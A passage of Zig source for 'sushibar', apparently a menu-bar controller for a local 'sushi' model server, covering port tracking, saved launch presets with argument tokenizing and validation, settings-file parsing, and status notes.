    const dir = std.fs.path.dirname(exe_path) orelse return null;
    return std.fmt.bufPrint(buf, "{s}/{s}", .{ dir, name }) catch null;
}

// ── Ports ────────────────────────────────────────────────────────────────

/// The local address of a listening socket.
pub const Addr = union(enum) { v4: [4]u8, v6: [16]u8 };

pub const loopback: Addr = .{ .v4 = .{ 127, 0, 0, 1 } };

/// A process listening on a TCP port, bound to `addr`.
pub const Listener = struct { pid: i32, port: u16, addr: Addr = loopback };

/// Where a client reaches a socket bound to `a`: a wildcard or loopback bind answers on 127.0.0.1, any other bind
/// only on its own address (an IPv4-mapped one as IPv4).
pub fn reachable(a: Addr) Addr {
    const v4: [4]u8 = switch (a) {
        .v4 => |b| b,
        .v6 => |b| blk: {
            const mapped = std.mem.allEqual(u8, b[0..10], 0) and b[10] == 0xff and b[11] == 0xff;
            if (mapped) break :blk b[12..16].*;
            if (std.mem.allEqual(u8, b[0..15], 0) and b[15] <= 1) return loopback;
            return a;
        },
    };
    return if (v4[0] == 127 or std.mem.eql(u8, &v4, &.{ 0, 0, 0, 0 })) loopback else .{ .v4 = v4 };
}

/// `a` as the host of a URL: IPv6 in brackets.
pub fn hostText(buf: []u8, a: Addr) []const u8 {
    return (switch (a) {
        .v4 => |b| std.fmt.bufPrint(buf, "{d}.{d}.{d}.{d}", .{ b[0], b[1], b[2], b[3] }),
        .v6 => |b| std.fmt.bufPrint(buf, "[{f}]", .{std.Io.net.Ip6Address.Unresolved{ .bytes = b, .interface_name = null }}),
    }) catch "";
}

/// The `http://host:port` origin of the server on `port`: the address its listener is bound to, else loopback.
pub fn originOf(buf: []u8, listeners: []const Listener, port: u16) []const u8 {
    const bound = for (listeners) |l| {
        if (l.port == port) break l.addr;
    } else loopback;
    var host: [48]u8 = undefined;
    return std.fmt.bufPrint(buf, "http://{s}:{d}", .{ hostText(&host, reachable(bound)), port }) catch "";
}

pub const StopPlan = union(enum) { none, now: i32, confirm: i32 };

pub fn planStop(ours: ?i32, watched: u16, listeners: []const Listener) StopPlan {
    if (ours) |pid| return .{ .now = pid };
    for (listeners) |l| if (l.port == watched and l.pid > 1) return .{ .confirm = l.pid };
    return .none;
}

/// A port typed into the Other Port dialog.
pub fn parsePortText(text: []const u8) ?u16 {
    return parsePort(std.mem.trim(u8, text, " \t\r\n"));
}

pub const port_placeholder: [*:0]const u8 = "e.g. 8080";
pub const port_hint: [*:0]const u8 = "1–65535";

/// An explicit `--port` beats the saved one, which beats the default port.
pub fn choosePort(explicit: ?u16, saved: ?u16, default: u16) u16 {
    return explicit orelse saved orelse default;
}

pub const max_saved = 16;

/// The ports the user added, beside the default port that is always listed. Oldest first.
pub const SavedPorts = struct {
    list: [max_saved]u16 = undefined,
    n: usize = 0,

    pub fn items(self: *const SavedPorts) []const u16 {
        return self.list[0..self.n];
    }

    pub fn has(self: *const SavedPorts, p: u16) bool {
        return std.mem.indexOfScalar(u16, self.items(), p) != null;
    }

    /// The default port is listed on its own and never saved; a full list drops its oldest.
    pub fn add(self: *SavedPorts, p: u16, default: u16) void {
        if (p == default or self.has(p)) return;
        if (self.n == max_saved) self.remove(self.list[0]);
        self.list[self.n] = p;
        self.n += 1;
    }

    pub fn remove(self: *SavedPorts, p: u16) void {
        const i = std.mem.indexOfScalar(u16, self.items(), p) orelse return;
        std.mem.copyForwards(u16, self.list[i .. self.n - 1], self.list[i + 1 .. self.n]);
        self.n -= 1;
    }
};

/// The longest model id sushibar remembers and sends back to Load; a longer one is never stored cut.
pub const max_model = 512;

/// What the saved last model becomes when the watched server lists `model`, `full_len` bytes long, as ready.
pub const Remember = enum { keep, store, too_long };

pub fn rememberModel(last: []const u8, model: []const u8, full_len: usize) Remember {
    if (model.len == 0) return .keep;
    if (full_len > max_model) return .too_long;
    return if (std.mem.eql(u8, last, model)) .keep else .store;
}

pub fn modelTooLongNote(buf: []u8, port: u16) []const u8 {
    return std.fmt.bufPrint(buf, "Port {d}: the model id is over {d} bytes, so Load cannot bring it back", .{ port, max_model }) catch "The model id is too long to remember";
}

// ── Launch presets & custom server arguments (#1366) ─────────────────────

pub const max_presets: usize = 5;
pub const preset_name_max: usize = 48;
pub const preset_args_max: usize = 1024;
pub const max_custom_tokens: usize = 64;

pub const Preset = struct {
    name: FixedStr(preset_name_max) = .{},
    args: FixedStr(preset_args_max) = .{},

    pub fn isEmpty(self: *const Preset) bool {
        return std.mem.trim(u8, self.name.get(), " \t\r\n").len == 0 and
            std.mem.trim(u8, self.args.get(), " \t\r\n").len == 0;
    }

    pub fn hasArgs(self: *const Preset) bool {
        return std.mem.trim(u8, self.args.get(), " \t\r\n").len > 0;
    }

    pub fn displayName(self: *const Preset, index: usize, buf: []u8) []const u8 {
        const trimmed = std.mem.trim(u8, self.name.get(), " \t\r\n");
        if (trimmed.len > 0) return trimmed;
        return std.fmt.bufPrint(buf, "Slot {d}", .{index + 1}) catch "Slot";
    }
};

pub const ActiveSource = enum { default, cli, preset };

pub const PresetStore = struct {
    slots: [max_presets]Preset = @splat(.{}),
    active: ?u8 = null,

    pub fn anyConfigured(self: *const PresetStore) bool {
        if (self.active != null) return true;
        for (self.slots) |slot| if (!slot.isEmpty()) return true;
        return false;
    }

    pub fn activePreset(self: *const PresetStore) ?*const Preset {
        const idx = self.active orelse return null;
        if (idx >= max_presets) return null;
        return &self.slots[idx];
    }
};

pub const TokenizeError = error{ UnclosedQuote, TooManyArgs, BufferTooSmall };
pub const CustomArgsError = error{
    UnclosedQuote,
    TooManyArgs,
    BufferTooSmall,
    ConflictingPortFlag,
    ConflictingFlag,
    EqualsJoinedFlag,
};

pub const TokenizedArgs = struct {
    tokens: [max_custom_tokens][]const u8 = undefined,
    len: usize = 0,

    pub fn slice(self: *const TokenizedArgs) []const []const u8 {
        return self.tokens[0..self.len];
    }
};

fn isSpaceOrTab(c: u8) bool {
    return c == ' ' or c == '\t';
}

fn isWhitespace(c: u8) bool {
    return c == ' ' or c == '\t' or c == '\r' or c == '\n';
}

fn isSushiBinToken(tok: []const u8) bool {
    return std.mem.eql(u8, tok, "sushi") or std.mem.endsWith(u8, tok, "/sushi");
}

fn isServeToken(tok: []const u8) bool {
    return std.mem.eql(u8, tok, "serve") or std.mem.eql(u8, tok, "--serve");
}

/// Tokenizes user-entered custom launch arguments without home-tilde expansion.
pub fn tokenizeCustomArgs(raw: []const u8, out_buf: []u8, out: *TokenizedArgs) TokenizeError!void {
    return tokenizeCustomArgsWithHome(raw, null, out_buf, out);
}

/// Tokenizes user-entered custom launch arguments:
/// - Handles whitespace & newlines (multi-line flags), `#` full-line comments, single quotes `'...'`,
///   double quotes `"..."` (with `\"` / `\\` escapes), and backslash-escaped spaces/chars outside quotes.
/// - Expands unquoted leading `~` or `~/` tokens against `home` when non-empty (leaving quoted `"~/..."`
///   or `'~/...'` literal).
/// - Returns `error.UnclosedQuote` if a single or double quote is left open.
/// - Strips a leading `sushi` (or `.../sushi`) token and any immediately following `serve` / `--serve`
///   token, as well as bare leading `serve` / `--serve`, so users can paste full commands or bare flags.
pub fn tokenizeCustomArgsWithHome(raw: []const u8, home: ?[]const u8, out_buf: []u8, out: *TokenizedArgs) TokenizeError!void {
    out.len = 0;
    var pos: usize = 0;
    var i: usize = 0;
    var at_line_start = true;
    const home_dir = if (home) |h| (if (h.len > 0) std.mem.trimEnd(u8, h, "/") else "") else "";

    while (i < raw.len) {
        // Skip whitespace and full-line `#` comments.
        while (i < raw.len) {
            const c = raw[i];
            if (c == '\n') {
                at_line_start = true;
                i += 1;
            } else if (c == '\r' or isSpaceOrTab(c)) {
                i += 1;
            } else if (at_line_start and c == '#') {
                while (i < raw.len and raw[i] != '\n') : (i += 1) {}
            } else {
                break;
            }
        }
        if (i >= raw.len) break;

        at_line_start = false;
        const tok_start = pos;
        var has_token = false;
        const first_char = raw[i];
        const started_unquoted_tilde = first_char == '~' and home_dir.len > 0 and
            (i + 1 == raw.len or raw[i + 1] == '/' or isWhitespace(raw[i + 1]));

        while (i < raw.len) {
            const c = raw[i];
            if (isWhitespace(c)) break;
            if (c == '\'') {
                has_token = true;
                i += 1;
                var closed = false;
                while (i < raw.len) : (i += 1) {
                    if (raw[i] == '\'') {
                        closed = true;
                        i += 1;
                        break;
                    }
                    if (pos >= out_buf.len) return error.BufferTooSmall;
                    out_buf[pos] = raw[i];
                    pos += 1;
                }
                if (!closed) return error.UnclosedQuote;
            } else if (c == '"') {
                has_token = true;
                i += 1;
                var closed = false;
                while (i < raw.len) {
                    if (raw[i] == '"') {
                        closed = true;
                        i += 1;
                        break;
                    }
                    if (raw[i] == '\\' and i + 1 < raw.len and (raw[i + 1] == '"' or raw[i + 1] == '\\')) {
                        if (pos >= out_buf.len) return error.BufferTooSmall;
                        out_buf[pos] = raw[i + 1];
                        pos += 1;
                        i += 2;
                        continue;
                    }
                    if (pos >= out_buf.len) return error.BufferTooSmall;
                    out_buf[pos] = raw[i];
                    pos += 1;
                    i += 1;
                }
                if (!closed) return error.UnclosedQuote;
            } else if (c == '\\' and i + 1 < raw.len) {
                const next = raw[i + 1];
                if (next == '\n') {
                    // Shell line continuation (`\` + newline).
                    i += 2;
                    continue;
                }
                if (next == '\r' and i + 2 < raw.len and raw[i + 2] == '\n') {
                    i += 3;
                    continue;
                }
                has_token = true;
                if (pos >= out_buf.len) return error.BufferTooSmall;
                out_buf[pos] = next;
                pos += 1;
                i += 2;
            } else {
                if (!has_token and started_unquoted_tilde) {
                    has_token = true;
                    if (pos + home_dir.len > out_buf.len) return error.BufferTooSmall;
                    @memcpy(out_buf[pos..][0..home_dir.len], home_dir);
                    pos += home_dir.len;
                    i += 1;
                    continue;
                }
                has_token = true;
                if (pos >= out_buf.len) return error.BufferTooSmall;
                out_buf[pos] = c;
                pos += 1;
                i += 1;
            }
        }

        if (has_token) {
            if (out.len >= max_custom_tokens) return error.TooManyArgs;
            out.tokens[out.len] = out_buf[tok_start..pos];
            out.len += 1;
        }
    }

    // Smart prefix stripping: `[.../sushi] [serve|--serve]`.
    if (out.len > 0) {
        var drop: usize = 0;
        if (isSushiBinToken(out.tokens[0])) {
            drop = 1;
            if (out.len > 1 and isServeToken(out.tokens[1])) drop = 2;
        } else if (isServeToken(out.tokens[0])) {
            drop = 1;
        }
        if (drop > 0) {
            const rem = out.len - drop;
            for (0..rem) |k| out.tokens[k] = out.tokens[k + drop];
            out.len = rem;
        }
    }
}

fn isConflictingPortToken(tok: []const u8) bool {
    return std.mem.eql(u8, tok, "--port") or std.mem.startsWith(u8, tok, "--port=");
}

fn isConflictingServeToken(tok: []const u8) bool {
    return std.mem.eql(u8, tok, "-p") or
        std.mem.eql(u8, tok, "--prompt") or
        std.mem.startsWith(u8, tok, "--prompt=") or
        std.mem.eql(u8, tok, "--help") or
        std.mem.eql(u8, tok, "-h") or
        std.mem.eql(u8, tok, "--version") or
        std.mem.eql(u8, tok, "-v");
}

pub fn argsHaveConflictingPort(args: []const []const u8) bool {
    for (args) |a| {
        if (isConflictingPortToken(a)) return true;
    }
    return false;
}

pub fn argsHaveConflictingServeFlag(args: []const []const u8) bool {
    for (args) |a| {
        if (isConflictingServeToken(a)) return true;
    }
    return false;
}

/// Shared tokenization capacity matching `buildServerArgv`'s `argv_str` budget so `validateCustomArgsWithHome`,
/// `effectiveCommandPreviewWithHome`, and `startServer` always agree after `~/` expansion.
pub const expanded_args_cap: usize = 8192;

/// Validates tokenized preset arguments against flags that conflict with `sushibar`'s managed `sushi --serve`
/// lifecycle or that `sushi`'s CLI parser refuses (`=`-joined flags).
pub fn validateTokens(tokens: []const []const u8) ?CustomArgsError {
    for (tokens) |tok| {
        if (isConflictingPortToken(tok)) return error.ConflictingPortFlag;
        if (isConflictingServeToken(tok)) return error.ConflictingFlag;
        if (std.mem.startsWith(u8, tok, "--") and tok.len > 3) {
            if (std.mem.indexOfScalar(u8, tok[2..], '=')) |eq| {
                if (eq > 0 and std.ascii.isAlphabetic(tok[2])) {
                    var flag_like = true;
                    for (tok[2 .. 2 + eq]) |ch| {
                        if (!(std.ascii.isAlphanumeric(ch) or ch == '-' or ch == '_')) {
                            flag_like = false;
                            break;
                        }
                    }
                    if (flag_like) return error.EqualsJoinedFlag;
                }
            }
        }
    }
    return null;
}

pub fn validateCustomArgs(raw: []const u8) ?CustomArgsError {
    return validateCustomArgsWithHome(raw, null);
}

pub fn validateCustomArgsWithHome(raw: []const u8, home: ?[]const u8) ?CustomArgsError {
    var tok_buf: [expanded_args_cap]u8 = undefined;
    var parsed: TokenizedArgs = .{};
    tokenizeCustomArgsWithHome(raw, home, &tok_buf, &parsed) catch |err| return err;
    return validateTokens(parsed.slice());
}

pub fn customArgsErrorMessage(err: CustomArgsError) []const u8 {
    return switch (err) {
        error.UnclosedQuote => "Unclosed quote — close \" or '",
        error.TooManyArgs => "Too many arguments (max 64)",
        error.BufferTooSmall => "Arguments too long",
        error.ConflictingPortFlag => "Port is managed by the Port menu — remove --port",
        error.ConflictingFlag => "Conflicts with --serve — remove -p/--prompt/--help/--version",
        error.EqualsJoinedFlag => "Use space instead of '=' (e.g. --kv-quant 8)",
    };
}

/// Concise menu note (`<= 42` chars) that fits cleanly without mid-word ellipsis and routes clicks to Launch Presets.
pub fn customArgsShortNote(err: CustomArgsError) []const u8 {
    return switch (err) {
        error.UnclosedQuote => "Preset quote error — open Launch Presets",
        error.TooManyArgs => "Preset has too many args — open Presets",
        error.BufferTooSmall => "Preset args too long — open Presets",
        error.ConflictingPortFlag => "Remove --port from preset — open Presets",
        error.ConflictingFlag => "Preset flag conflict — open Launch Presets",
        error.EqualsJoinedFlag => "Use space not '=' — open Launch Presets",
    };
}

/// Formats why a spawned `sushi` server failed before answering: surfaces the exact stderr refusal line when
/// available, otherwise falls back to `startedExitNote`.
pub fn startedFailureNote(buf: []u8, st: Started, how: Exit, stderr_text: []const u8) []const u8 {
    if (!st.answered and stderr_text.len > 0) {
        const line = failureLine(stderr_text);
        if (!std.mem.eql(u8, line, "no answer")) {
            return std.fmt.bufPrint(buf, "Port {d}: {s}", .{ st.port, line }) catch startedExitNote(buf, st, how);
        }
    }
    return startedExitNote(buf, st, how);
}

/// True when `args` explicitly sets `--host` (only space-separated `--host`; `sushi` rejects `--host=...`).
pub fn argsHaveHost(args: []const []const u8) bool {
    for (args) |a| {
        if (std.mem.eql(u8, a, "--host")) return true;
    }
    return false;
}

/// Builds the NUL-terminated argv for `sushi --serve --port <port> [--host 0.0.0.0] [extra...]`.
/// Omits `--host 0.0.0.0` when `extra` already supplies `--host`; refuses conflicting `--port` and serve flags.
pub fn buildServerArgv(
    sushi: [*:0]const u8,
    port_z: [*:0]const u8,
    lan: bool,
    extra: []const []const u8,
    str_buf: []u8,
    out_argv: [][*:0]const u8,
) error{ BufferTooSmall, TooManyArgs, ConflictingFlag }![]const [*:0]const u8 {
    if (argsHaveConflictingPort(extra) or argsHaveConflictingServeFlag(extra)) return error.ConflictingFlag;
    var n: usize = 0;
    const add_lan = lan and !argsHaveHost(extra);
    const base_n: usize = if (add_lan) 6 else 4;
    if (base_n + extra.len > out_argv.len) return error.TooManyArgs;

    out_argv[0] = sushi;
    out_argv[1] = "--serve";
    out_argv[2] = "--port";
    out_argv[3] = port_z;
    n = 4;
    if (add_lan) {
        out_argv[4] = "--host";
        out_argv[5] = lan_host;
        n = 6;
    }

    var pos: usize = 0;
    for (extra) |tok| {
        if (pos + tok.len + 1 > str_buf.len) return error.BufferTooSmall;
        @memcpy(str_buf[pos..][0..tok.len], tok);
        str_buf[pos + tok.len] = 0;
        out_argv[n] = @ptrCast(str_buf[pos..].ptr);
        pos += tok.len + 1;
        n += 1;
    }
    return out_argv[0..n];
}

fn writeShellToken(w: *std.Io.Writer, tok: []const u8) !void {
    var needs_quote = tok.len == 0;
    for (tok) |c| {
        if (isWhitespace(c) or c == '"' or c == '\'' or c == '\\') {
            needs_quote = true;
            break;
        }
    }
    if (!needs_quote) {
        try w.writeAll(tok);
        return;
    }
    try w.writeByte('"');
    for (tok) |c| {
        if (c == '"' or c == '\\') try w.writeByte('\\');
        try w.writeByte(c);
    }
    try w.writeByte('"');
}

pub fn formatCliTail(buf: []u8, tail: []const []const u8) []const u8 {
    var w: std.Io.Writer = .fixed(buf);
    for (tail, 0..) |tok, i| {
        if (i > 0) w.writeByte(' ') catch break;
        writeShellToken(&w, tok) catch break;
    }
    return trimIncompleteUtf8(w.buffered());
}

pub const PreviewResult = struct {
    text: []const u8,
    is_error: bool = false,
};

/// Formats the live single-line effective command preview for a preset slot, or a concise validation error.
pub fn effectiveCommandPreview(buf: []u8, port: u16, lan: bool, raw_args: []const u8) PreviewResult {
    return effectiveCommandPreviewWithHome(buf, port, lan, raw_args, null);
}

pub fn effectiveCommandPreviewWithHome(buf: []u8, port: u16, lan: bool, raw_args: []const u8, home: ?[]const u8) PreviewResult {
    var tok_buf: [expanded_args_cap]u8 = undefined;
    var parsed: TokenizedArgs = .{};
    tokenizeCustomArgsWithHome(raw_args, home, &tok_buf, &parsed) catch |err| {
        return .{ .text = customArgsErrorMessage(err), .is_error = true };
    };
    const extra = parsed.slice();
    if (validateTokens(extra)) |verr| {
        return .{ .text = customArgsErrorMessage(verr), .is_error = true };
    }
    var w: std.Io.Writer = .fixed(buf);
    w.print("→ sushi --serve --port {d}", .{port}) catch return .{ .text = "→ sushi --serve" };
    if (lan and !argsHaveHost(extra)) {
        w.print(" --host {s}", .{lan_host}) catch {};
    }
    for (extra) |tok| {
        w.writeByte(' ') catch break;
        writeShellToken(&w, tok) catch break;
    }
    return .{ .text = trimIncompleteUtf8(w.buffered()), .is_error = false };
}

/// Formats a compact 1-line preview of a preset's raw args (collapsing newlines/whitespace) for collapsed cards.
pub fn compactArgsPreview(buf: []u8, raw_args: []const u8) []const u8 {
    var tok_buf: [preset_args_max + 64]u8 = undefined;
    var parsed: TokenizedArgs = .{};
    tokenizeCustomArgs(raw_args, &tok_buf, &parsed) catch {
        // On syntax error, still show trimmed single-line raw text so the user sees what is in the slot.
        var n: usize = 0;
        var prev_space = true;
        for (raw_args) |c| {
            if (isWhitespace(c)) {
                if (!prev_space and n < buf.len) {
                    buf[n] = ' ';
                    n += 1;
                    prev_space = true;
                }
            } else if (n < buf.len) {
                buf[n] = c;
                n += 1;
                prev_space = false;
            }
        }
        while (n > 0 and buf[n - 1] == ' ') n -= 1;
        return trimIncompleteUtf8(buf[0..n]);
    };
    return formatCliTail(buf, parsed.slice());
}

pub const PresetsButtonInfo = struct {
    active: bool = false,
    tip: []const u8 = "Launch Presets — Custom sushi server arguments",
};

/// Active orange-dot state and descriptive tooltip for the `⋯` button beside `Load`.
pub fn presetsButtonInfo(
    tip_buf: []u8,
    source: ActiveSource,
    cli_tail: []const []const u8,
    store: *const PresetStore,
) PresetsButtonInfo {
    return presetsButtonInfoWithHome(tip_buf, source, cli_tail, store, null);
}

pub fn presetsButtonInfoWithHome(
    tip_buf: []u8,
    source: ActiveSource,
    cli_tail: []const []const u8,
    store: *const PresetStore,
    home: ?[]const u8,
) PresetsButtonInfo {
    switch (source) {
        .cli => if (cli_tail.len > 0) {
            var tail_b: [256]u8 = undefined;
            const tail_str = formatCliTail(&tail_b, cli_tail);
            const tip = std.fmt.bufPrint(tip_buf, "Launch Presets — CLI override: -- {s}", .{tail_str}) catch "Launch Presets — CLI override active";
            return .{ .active = true, .tip = tip };
        },
        .preset => if (store.active) |idx| if (idx < max_presets) {
            const slot = &store.slots[idx];
            var nb: [64]u8 = undefined;
            const name = slot.displayName(idx, &nb);
            if (validateCustomArgsWithHome(slot.args.get(), home)) |err| {
                const why = switch (err) {
                    error.UnclosedQuote => "unclosed quote",
                    error.TooManyArgs => "too many args",
                    error.BufferTooSmall => "args too long",
                    error.ConflictingPortFlag => "remove --port",
                    error.ConflictingFlag => "conflicting flag",
                    error.EqualsJoinedFlag => "use space not '='",
                };
                const tip = std.fmt.bufPrint(tip_buf, "Launch Presets — {s} (error: {s})", .{ name, why }) catch "Launch Presets — Active preset has invalid arguments";
                return .{ .active = true, .tip = tip };
            }
            var ab: [256]u8 = undefined;
            const args_s = compactArgsPreview(&ab, slot.args.get());
            if (args_s.len > 0) {
                const tip = std.fmt.bufPrint(tip_buf, "Launch Presets — {s}: {s}", .{ name, args_s }) catch "Launch Presets — Custom preset active";
                return .{ .active = true, .tip = tip };
            }
            const tip = std.fmt.bufPrint(tip_buf, "Launch Presets — {s} (no extra args)", .{name}) catch "Launch Presets — Custom sushi server arguments";
            return .{ .active = false, .tip = tip };
        },
        .default => {},
    }
    return .{ .active = false, .tip = "Launch Presets — Custom sushi server arguments" };
}

/// `sushibar.json`: the watched port, the ports added to the menu, the model the watched server last had loaded,
/// whether Start binds the LAN, and the 5 saved launch presets.
pub const Saved = struct {
    port: ?u16 = null,
    ports: SavedPorts = .{},
    lan: bool = false,
    model_buf: [max_model]u8 = undefined,
    model_len: usize = 0,
    presets: PresetStore = .{},

    pub fn model(self: *const Saved) []const u8 {
        return self.model_buf[0..self.model_len];
    }
};

/// A file from before added ports holds the one key `port`; one from before the model has no `model`; one from
/// before the LAN switch has no `lan`; one from before launch presets has no `presets`/`active_preset`.
pub fn parseSaved(text: []const u8) Saved {
    const WireSaved = struct {
        port: ?std.json.Value = null,
        ports: ?std.json.Value = null,
        model: ?std.json.Value = null,
        lan: ?std.json.Value = null,
        presets: ?std.json.Value = null,
        active_preset: ?std.json.Value = null,
    };
    var scratch: [saved_max_bytes * 2]u8 = undefined;
    var arena: std.heap.FixedBufferAllocator = .init(&scratch);
    const doc = std.json.parseFromSliceLeaky(WireSaved, arena.allocator(), text, .{ .ignore_unknown_fields = true }) catch return .{};
    var out: Saved = .{};
    if (doc.port) |p| out.port = default_port_mod.fromValue(p);
    if (doc.ports) |list| if (list == .array) for (list.array.items) |item| {
        const p = default_port_mod.fromValue(item) orelse continue;
        out.ports.add(p, 0);
    };
    if (doc.model) |m| if (m == .string and m.string.len <= max_model) {
        @memcpy(out.model_buf[0..m.string.len], m.string);
        out.model_len = m.string.len;
    };
    if (doc.lan) |l| if (l == .bool) {
        out.lan = l.bool;
    };
    if (doc.presets) |plist| if (plist == .array) {
        const count = @min(plist.array.items.len, max_presets);
        for (plist.array.items[0..count], 0..) |item, i| {
            if (item != .object) continue;
            if (item.object.get("name")) |nv| if (nv == .string) out.presets.slots[i].name.set(nv.string);
            if (item.object.get("args")) |av| if (av == .string) out.presets.slots[i].args.set(av.string);
        }
    };
    if (doc.active_preset) |ap| if (ap == .integer and ap.integer >= 0 and ap.integer < max_presets) {
        out.presets.active = @intCast(ap.integer);
    };
    return out;
}
pub const saved_max_bytes = 36864;

pub fn formatSaved(buf: []u8, watched: u16, ports: []const u16, model: []const u8, lan: bool) []const u8 {
    return formatSavedWithPresets(buf, watched, ports, model, lan, .{});
}

pub fn formatSavedWithPresets(buf: []u8, watched: u16, ports: []const u16, model: []const u8, lan: bool, presets: PresetStore) []const u8 {
    var w: std.Io.Writer = .fixed(buf);
    w.print("{{\"port\":{d},\"ports\":[", .{watched}) catch return "";
    for (ports, 0..) |p, i| w.print("{s}{d}", .{ if (i > 0) "," else "", p }) catch return "";
    w.writeAll("]") catch return "";
    if (model.len > 0) w.print(",\"model\":{f}", .{json_text.Str{ .s = model }}) catch return "";
    if (lan) w.writeAll(",\"lan\":true") catch return "";
    if (presets.anyConfigured()) {
        w.writeAll(",\"presets\":[") catch return "";
        for (presets.slots, 0..) |slot, i| {
            if (i > 0) w.writeByte(',') catch return "";
            w.print("{{\"name\":{f},\"args\":{f}}}", .{
                json_text.Str{ .s = slot.name.get() },
                json_text.Str{ .s = slot.args.get() },
            }) catch return "";
        }
        w.writeByte(']') catch return "";
        if (presets.active) |idx| if (idx < max_presets) {
            w.print(",\"active_preset\":{d}", .{idx}) catch return "";
        };
    }
    w.writeAll("}\n") catch return "";
    return w.buffered();
}

/// The bind `Listen on LAN` gives a started server: every interface, so devices on the network reach it.
pub const lan_host: [*:0]const u8 = "0.0.0.0";

/// A socket bound to `a` answers other machines too: loopback binds (127.x and `::1`) are this Mac's alone; a
/// wildcard or an interface address is reachable over the LAN.
pub fn lanBound(a: Addr) bool {
    const v4: [4]u8 = switch (a) {
        .v4 => |b| b,
        .v6 => |b| blk: {
            const mapped = std.mem.allEqual(u8, b[0..10], 0) and b[10] == 0xff and b[11] == 0xff;
            if (mapped) break :blk b[12..16].*;
            return !(std.mem.allEqual(u8, b[0..15], 0) and b[15] == 1);
        },
    };
    return v4[0] != 127;
}

/// The note `Listen on LAN` leaves after a click: it changes what the next Start binds, never a running server.
/// The text fits `note_title_max` so the menu shows it whole.
pub fn lanNote(buf: []u8, lan: bool) []const u8 {
    return (if (lan)
        std.fmt.bufPrint(buf, "Next Start listens on the LAN ({s})", .{lan_host})
    else
        std.fmt.bufPrint(buf, "Next Start listens on this Mac only", .{})) catch "";
}

/// The body of `POST /v1/load-model` for the model Load brings back; `default` is what the web page's switch sends.
pub fn loadModelBody(buf: []u8, model: []const u8) []const u8 {
    return std.fmt.bufPrint(buf, "{{\"model\":{f},\"default\":true}}", .{json_text.Str{ .s = model }}) catch "";
}

/// The body of `POST /v1/unload-model`.
pub fn unloadModelBody(buf: []u8, model: []const u8) []const u8 {
    return std.fmt.bufPrint(buf, "{{\"model\":{f}}}", .{json_text.Str{ .s = model }}) catch "";
}

/// The port the Port menu lists first and never lets go: `server.port` of `model-settings.json`, else the built-in
/// one. The same rule as the server's, through `default_port.fromValue`.
pub fn defaultPortOf(arena: std.mem.Allocator, settings_json: []const u8) u16 {
    const Doc = struct { server: ?struct { port: ?std.json.Value = null } = null };
    const doc = std.json.parseFromSliceLeaky(Doc, arena, settings_json, .{ .ignore_unknown_fields = true }) catch return default_port;
    const server = doc.server orelse return default_port;
    return default_port_mod.fromValue(server.port orelse return default_port) orelse default_port;
}

/// Where the watch goes when `removed` is forgotten: the default port if it was the watched one.
pub fn afterRemove(watched: u16, removed: u16, default: u16) u16 {
    return if (watched == removed) default else watched;
}

/// A child's wait status: its exit code, or the signal that ended it.
pub const Exit = union(enum) { code: u8, signal: u8 };

pub fn exitOf(status: u32) Exit {
    const sig: u8 = @intCast(status & 0x7f);
    return if (sig == 0) .{ .code = @intCast((status >> 8) & 0xff) } else .{ .signal = sig };
}

pub const note_kept_ms: i64 = 60_000;

/// A note with news, not a problem, is dropped when the menu opens a minute or more after it was given.
pub fn noteKept(problem: bool, at_ms: i64, open_ms: i64) bool {
    return problem or open_ms - at_ms < note_kept_ms;
}

/// Who owns a note: the update flow, a server that went away or did not start, a failed model load/unload, or anything else.
pub const NoteKind = enum { update, server, model_load, model_unload, presets, other };

/// A finished update check replaces the notes about updates and no other: a crash note stays.
pub fn checkReplacesNote(kind: NoteKind) bool {
    return kind == .update;
}

/// A server-kind note on `note_port` goes when a server answers there again.
pub fn recoveryClearsNote(kind: NoteKind, note_port: u16, recovered_port: u16) bool {
    return kind == .server and recovered_port != 0 and note_port == recovered_port;
}

/// A failed model-load note on `note_port` clears once that port is loading, has a model loaded, or went offline;
/// a failed unload note clears once that port answers with no model loaded (and is not loading) or went offline.
pub fn modelStateClearsNote(kind: NoteKind, note_port: u16, port: u16, link: Link, loading: bool, has_model: bool) bool {
    if (note_port == 0 or note_port != port) return false;
    const authed = link == .up or link == .metrics_off;
    return switch (kind) {
        .model_load => link == .offline or (authed and (loading or has_model)),
        .model_unload => link == .offline or (authed and !loading and !has_model),
        .update, .server, .presets, .other => false,
    };
}

/// Starting or completing a model operation on `op_port` clears any prior model load/unload error on that port.
pub fn modelOpClearsNote(kind: NoteKind, note_port: u16, op_port: u16) bool {
    if (note_port == 0 or note_port != op_port) return false;
    return kind == .model_load or kind == .model_unload;
}

/// The longest a note is drawn in the menu; the item's tooltip has the rest, so the menu keeps its width.
pub const note_title_max = 46;

fn exitText(buf: []u8, e: Exit) []const u8 {
    return (switch (e) {
        .code => |c| std.fmt.bufPrint(buf, "exit {d}", .{c}),
        .signal => |g| std.fmt.bufPrint(buf, "signal {d}", .{g}),
    }) catch "";
}

/// A server sushibar started exited before it ever answered.
pub fn startFailedNote(buf: []u8, port: u16, e: Exit) []const u8 {
    var eb: [16]u8 = undefined;
    return std.fmt.bufPrint(buf, "Port {d}: server did not start ({s})", .{ port, exitText(&eb, e) }) catch "Server did not start";
}

/// A server sushibar started answered and then exited on its own.
pub fn exitedNote(buf: []u8, port: u16, e: Exit) []const u8 {
    var eb: [16]u8 = undefined;
    return std.fmt.bufPrint(buf, "Port {d}: server exited ({s})", .{ port, exitText(&eb, e) }) catch "Server exited";
}

/// A server that sushibar did not start went away.
pub fn stoppedNote(buf: []u8, port: u16, hour: u8, minute: u8) []const u8 {
    return std.fmt.bufPrint(buf, "Port {d}: server stopped at {d:0>2}:{d:0>2}", .{ port, hour, minute }) catch "Server stopped";
}

/// A sushi listener and what its `/v1/models` said.
pub const Listing = struct { port: u16, pid: i32, model: ?[]const u8 = null, models: ModelsKnown = .unknown };

/// What the last `/v1/models` fetch of a listener said: not asked yet, answered, or did not answer.
pub const ModelsKnown = enum { unknown, answered, failed };

pub const PortEntry = struct { port: u16, checked: bool, listening: bool, model: ?[]const u8, models: ModelsKnown = .answered, removable: bool = false };

/// The Port submenu: the default port first, then the added ports, then the watched port when it is none of those. A
/// sushi on any other port is not listed. Every port but the default can be forgotten, the watched one too (even when
/// a file from before added ports or `--port` named it and it was never saved); the listener scan only gives a row its state.
pub fn portEntries(out: []PortEntry, watched: u16, default: u16, saved: []const u16, listings: []const Listing) []PortEntry {
    var n: usize = 0;
    const lead = [_][]const u16{ &.{default}, saved };
    for (lead) |ports| for (ports) |p| {
        if (n < out.len and !listed(out[0..n], p)) {
            out[n] = portEntry(p, watched, default, listings);
            n += 1;
        }
    };
